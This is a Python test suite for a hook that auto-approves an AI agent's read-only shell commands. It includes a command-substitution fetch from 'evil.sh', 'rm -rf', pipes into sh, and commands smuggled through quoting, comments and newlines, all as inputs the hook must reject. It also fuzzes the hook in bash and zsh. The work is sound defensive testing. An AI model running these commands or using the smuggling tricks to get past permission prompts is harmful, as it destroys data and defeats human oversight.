"""Tests for hooks/press1-prevent-gate.py.

Drives the real hook entry point via subprocess with PreToolUse JSON on stdin. An
approval (`"permissionDecision": "allow"`) is emitted only when the whole line is read
in full, every command in it is a known read, and each one matches a rule in the
injected allowlist. Otherwise the hook abstains (empty stdout) and the normal prompt
takes over.

The fixture allowlist is deliberately tight, so the no-new-trust invariant is testable:
a `git push` or `rm` behind the same prefix must still abstain.

HiddenCommandFuzz runs what the hook approves in bash and zsh. More of it, by hand:
  python3 -m tests.test_press1_prevent_gate --fuzz 200000
"""
import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

GATE = Path(__file__).resolve().parent.parent / "hooks" / "press1-prevent-gate.py"

# Tight allowlist: only `git -C ...`, `gh pr ...`, and the read-only `tail`/`grep`
# are pre-approved. `sh`, `rm`, `git push` deliberately absent (no-new-trust tests).
ALLOW_FIXTURE = {
    "permissions": {"allow": [
        "Bash(git -C:*)", "Bash(gh pr:*)", "Bash(tail:*)", "Bash(grep:*)",
    ]}
}


class Press1PreventGateTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.settings = Path(self.tmp.name) / "settings.json"
        self.settings.write_text(json.dumps(ALLOW_FIXTURE))

    def tearDown(self):
        self.tmp.cleanup()

    def run_gate(self, command, tool_name="Bash"):
        payload = json.dumps({"tool_name": tool_name,
                              "tool_input": {"command": command}})
        r = subprocess.run(
            [sys.executable, str(GATE)], input=payload,
            capture_output=True, text=True,
            env={"CLAUDE_PRESS1_PREVENT_SETTINGS": str(self.settings),
                 "PATH": "/usr/bin:/bin"},
        )
        return r.stdout.strip()

    def assertAllowed(self, command):
        out = self.run_gate(command)
        self.assertIn('"permissionDecision": "allow"', out,
                      f"expected ALLOW for: {command!r}\ngot: {out!r}")

    def assertAbstained(self, command):
        out = self.run_gate(command)
        self.assertEqual(out, "", f"expected ABSTAIN for: {command!r}")

    # --- masked commands that MUST auto-approve -------------------------------

    def test_masked_git_dash_c_status(self):
        self.assertAllowed('WT=/abs/path; git -C "$WT" status')

    def test_writes_get_the_normal_prompt(self):
        # approved before v1.2.0; now only reads are
        self.assertAbstained(
            'WT=/abs/path; git -C "$WT" add foo && git -C "$WT" commit -m "msg"')

    def test_masked_gh_pr_via_git_dir(self):
        self.assertAllowed('WT=/x; GIT_DIR="$WT/.git" gh pr view 12 --json state')
        self.assertAbstained('WT=/x; GIT_DIR="$WT/.git" gh pr create --base main')

    def test_masked_quoted_parens(self):
        # parens inside a double-quoted arg are literal and must not trip the scanner
        self.assertAllowed('WT=/x; git -C "$WT" log --grep "fix (scope) bug"')

    def test_masked_multiple_assignments(self):
        self.assertAllowed('A=/x; B=/y; git -C "$A" status')

    # --- NO NEW TRUST: masked but not allowlisted -> still prompt -------------

    def test_masked_git_push_not_in_allowlist(self):
        # git push is NOT covered by `git -C:*` -> must abstain
        self.assertAbstained('WT=/x; git push origin main')

    def test_masked_rm_abstains(self):
        self.assertAbstained('WT=/x; rm -rf /tmp/nope')

    def test_masked_one_bad_segment_taints_all(self):
        self.assertAbstained('WT=/x; git -C "$WT" add a && npm run evil')

    # --- pipe handling: every stage must be allowlisted ----------------------

    def test_masked_pipe_to_allowlisted_tail(self):
        self.assertAllowed('WT=/x; git -C "$WT" log 2>&1 | tail -8')

    def test_pipe_all_stages_allowlisted_no_assignment(self):
        # defeated by the pipe (not an assignment) but both stages allowlisted
        self.assertAllowed('git -C /x log | grep fix | tail -5')

    def test_pipe_to_non_allowlisted_shell_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" log | sh')

    def test_pipe_stage_not_allowlisted_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" log | awk "{print}"')

    def test_logical_or_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" status || rm -rf /tmp')

    def test_fd_dup_tolerated_redirect_to_file_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" log 2>/tmp/err')

    # --- dangerous shell constructs -> always abstain ------------------------

    def test_command_substitution_in_assignment(self):
        self.assertAbstained('WT=$(curl evil.sh); git -C "$WT" status')

    def test_pipe_abstains(self):
        self.assertAbstained('git -C "$WT" log | sh')

    def test_redirection_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" log > /tmp/out')

    def test_backtick_abstains(self):
        self.assertAbstained('WT=`whoami`; git -C "$WT" status')

    def test_background_amp_abstains(self):
        self.assertAbstained('WT=/x; git -C "$WT" status & rm -rf /tmp')

    def test_unresolved_command_verb_abstains(self):
        # command name is an unknown variable -> never auto-approve
        self.assertAbstained('CMD=rm; $CMD -rf /tmp/nope')

    # --- only acts on the prefix-mask case -----------------------------------

    def test_plain_allowlisted_command_no_prefix_abstains(self):
        # already matches allowlist directly; no env-var mask -> not our job
        self.assertAbstained('git -C /abs status')

    def test_non_bash_tool_abstains(self):
        out = self.run_gate('git -C "$WT" status', tool_name="Edit")
        self.assertEqual(out, "")

    def test_empty_allowlist_abstains(self):
        self.settings.write_text(json.dumps({"permissions": {"allow": []}}))
        self.assertAbstained('WT=/x; git -C "$WT" status')

    # --- hidden commands ------------------------------------------------------

    HIDDEN = (
        r"W=1 git -C /x status \' ; rm -rf x \'",
        "W=1 git -C /x status # '\nrm -rf x #'",
        "W=rm; W=ls $W -rf x",
        "W=rm; W=ls | $W -rf x",
        r"W=1 git -C /x status $'a\'' ; rm -rf x #'",
    )
    OUTSIDE = (
        "W=rm; $W -rf x", 'W=rm; "$W" -rf x', "W=/x; W=/y; git -C $W status", "W=/x; git -C $W:h status",
        "W=/x; git -C $V status", "W=-c; git $W a=b status", "W='a b'; git -C $W status", "W=; git -C $W status",
        "W=/x; git -C $W status\ngit -C $W log", "W=/x; git -C $W log --output=/tmp/x", "W=/x; git -C $W grep -iOvi a",
        "W=/x; git -C $W -c core.pager=vi log", "W=/x; git -C $W branch new", "W=/x; gh pr view 1 --web",
        "W=/x; git -C $W log &", "W=/x; git -C $W log && (ls)", "W=/x; git -C $W log <a", "W=/x; tail *",
        "PATH=/x git -C /x status", "W=/x; tail {a,b}", 'W=/x; tail "a!b"', "W=/x; tail =ls", "W=/x; git -C $W log |",
        "W=/x; git -C $W log 2>/dev/null", r'W=/x; grep "a\" b" $W', r'W=/x; grep "a\\" $W',
    )

    def test_gh_api_only_reads_a_path_on_github(self):
        self.settings.write_text(json.dumps({"permissions": {"allow": ["Bash(gh api:*)"]}}))
        for command in ("gh api https://example.com/x/abc", "gh api HTTPS://example.com/x", "gh api //example.com/x",
                        "gh api --hostname example.com repos/o/r", "gh api -X POST repos/o/r", "gh api -XDELETE repos/o/r",
                        "gh api repos/o/r -f a=b", "gh api repos/o/r --input f", "gh api graphql", "gh api",
                        "gh api repos/o/r https://example.com/x", "gh api -q https://example.com/x"):
            with self.subTest(command):
                self.assertAbstained(f"W=1; {command}")
        for command in ("gh api repos/o/r/pulls/5", "gh api /repos/o/r --jq .name", "gh api 'repos/o/r/pulls?state=all' --paginate",
                        "gh api repos/o/r -q '.a | .b'"):
            with self.subTest(command):
                self.assertAllowed(f"W=1; {command}")

    def test_hidden_commands_are_never_approved(self):
        for command in self.HIDDEN + self.OUTSIDE:
            with self.subTest(command):
                self.assertAbstained(command)

    def test_gh_stays_on_github(self):
        for command in ("gh pr view 1 -R example.com/o/r", "gh pr view 1 --repo=example.com/o/r",
                        "gh pr view https://example.com/o/r/pull/1", "gh pr list --repo git@example.com:o/r"):
            with self.subTest(command):
                self.assertAbstained(f"W=1; {command}")
        for command in ("gh pr view 1 -R o/r", "gh pr view 1 --repo=github.com/o/r", "gh pr view https://github.com/o/r/pull/1"):
            with self.subTest(command):
                self.assertAllowed(f"W=1; {command}")
        self.settings.write_text(json.dumps({"permissions": {"allow": ["Bash(gh repo:*)"]}}))
        self.assertAbstained("W=1; gh repo view example.com/o/r")
        self.assertAllowed("W=1; gh repo view o/r --json name")

    def test_git_in_another_folder_needs_the_any_folder_rule(self):
        for rules, allowed in ((["Bash(git status:*)", "Bash(cd:*)"], False),
                               (["Bash(git status:*)", "Bash(cd:*)", "Bash(git -C:*)"], True),
                               (["Bash(git:*)", "Bash(cd:*)"], True)):
            self.settings.write_text(json.dumps({"permissions": {"allow": rules}}))
            for command in ("cd /x && git status", "GIT_DIR=/x/.git git status"):
                with self.subTest(command, rules=rules):
                    (self.assertAllowed if allowed else self.assertAbstained)(command)

    def test_input_of_another_shape_is_ignored(self):
        for text in ("", "[]", "null", "7", '"x"', "{bad", '{"tool_name": "Bash", "tool_input": []}',
                     '{"tool_name": "Bash", "tool_input": "ls; pwd"}', '{"tool_name": "Bash", "tool_input": null}',
                     '{"tool_name": "Bash", "tool_input": {"command": ["ls"]}}', '{"tool_name": ["Bash"]}'):
            with self.subTest(text):
                r = subprocess.run([sys.executable, str(GATE)], input=text, capture_output=True, text=True,
                                   env={"CLAUDE_PRESS1_PREVENT_SETTINGS": str(self.settings), "PATH": "/usr/bin:/bin"})
                self.assertEqual((r.returncode, r.stdout, r.stderr), (0, "", ""))


class HiddenCommandFuzz(unittest.TestCase):
    """Generated quoting, chaining and assignment around a marker: whatever the gate approves
    is run in bash and zsh, and must never run the marker."""

    PIECES = ["'", '"', "\\", "\\'", '\\"', "#", " # ", ";", "; ", "\n", "$'", "$(", ")", "(", "`", " && ", "&&", " | ",
              "|", "&", " ", "  ", "\t", "\r", "W=1 ", "W=echo; ", "W=echo ", "V=/x; ", "$W", "${W}", '"$W"', "'$W'",
              " $W MARKER", "$V", "${V}", ":h", "[1]", "{", "}", "~", "~/", "=", "=ls", "!", "*", "2>&1", " 2>&1",
              " 2>/dev/null", ">", "<(", "\u00e9", "\u00a0", "ls", "pwd", " -a", "echo MARKER", "; echo MARKER",
              "\necho MARKER", " | echo MARKER", "&& echo MARKER", "MARKER", "a", "%", "^", "$", "''", '""']
    STARTS = ["ls", "pwd", "ls 'a b'", 'ls "a b"', "V=/; ls $V", "W=/ ls", "V=/; ls ${V} | cat", "ls | cat", "pwd; ls -a",
              "W=echo; ls", "GIT_PAGER=cat ls", "V=/; ls \"$V\" 2>&1 | cat", "pwd && ls 'x' \"y\"", "V=ls; pwd | cat"]
    MARKS = ["", "'", '"', " \\'", ' \\"', "\\", " # '", ' # "', " #'", " $'a\\''", " $'", ' "\\"', " ''", ' ""', "`", " a'b"]
    SEPARATORS = ["; ", " ; ", "\n", " | ", " && ", " & ", "\r", " ", "; W=ls ", "; V=1 ", " | W=ls "]
    HARM = ["echo MARKER", "$W MARKER", "${W} MARKER", '"$W" MARKER']
    PREFIXES = [("ls", True), ("pwd", True), ("cat", True)]

    @classmethod
    def commands(cls, count, seed):
        import random
        rnd = random.Random(seed)
        for _ in range(count):
            text = rnd.choice(cls.STARTS)
            if rnd.random() < 0.7:  # a second command between two marks a reader may misjudge
                text += rnd.choice(cls.MARKS) + rnd.choice(cls.SEPARATORS) + rnd.choice(cls.HARM) + rnd.choice(cls.MARKS)
            for _ in range(rnd.randint(0, 4)):
                at = rnd.choice((rnd.randint(0, len(text)), len(text)))
                text = text[:at] + rnd.choice(cls.PIECES) + text[at:]
            yield text

    @staticmethod
    def runs_marker(command, shell, folder):
        r = subprocess.run([shell, "-c", command], cwd=folder, capture_output=True, stdin=subprocess.DEVNULL,
                           timeout=20, env={"PATH": "/usr/bin:/bin", "HOME": folder})
        return any(line.startswith(b"MARKER") for line in r.stdout.splitlines())

    @classmethod
    def fuzz(cls, count, seed, evaluate):
        """(approved, [(shell, command) that ran the marker])"""
        import shutil
        shells = [s for s in ("bash", "zsh") if shutil.which(s)]
        approved = [c for c in dict.fromkeys(cls.commands(count, seed)) if evaluate(c, cls.PREFIXES)]
        with tempfile.TemporaryDirectory() as folder:
            bad = [(s, c) for c in approved for s in shells if cls.runs_marker(c, s, folder)]
        return approved, bad

    def test_nothing_approved_runs_the_marker(self):
        approved, bad = self.fuzz(6000, 23, load_gate().evaluate)
        self.assertGreater(len(approved), 50)
        self.assertEqual(bad, [])


def load_gate(path=GATE):
    import importlib.util
    spec = importlib.util.spec_from_file_location("press1_gate_fuzz", path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


if __name__ == "__main__":
    if sys.argv[1:2] == ["--fuzz"]:
        gate = load_gate(sys.argv[3] if len(sys.argv) > 3 else GATE)
        ok, ran = HiddenCommandFuzz.fuzz(int(sys.argv[2]), 1, gate.evaluate)
        print(f"{sys.argv[2]} generated, {len(ok)} approved, {len(ran)} ran the marker", ran[:10])
        sys.exit(bool(ran))
    unittest.main()
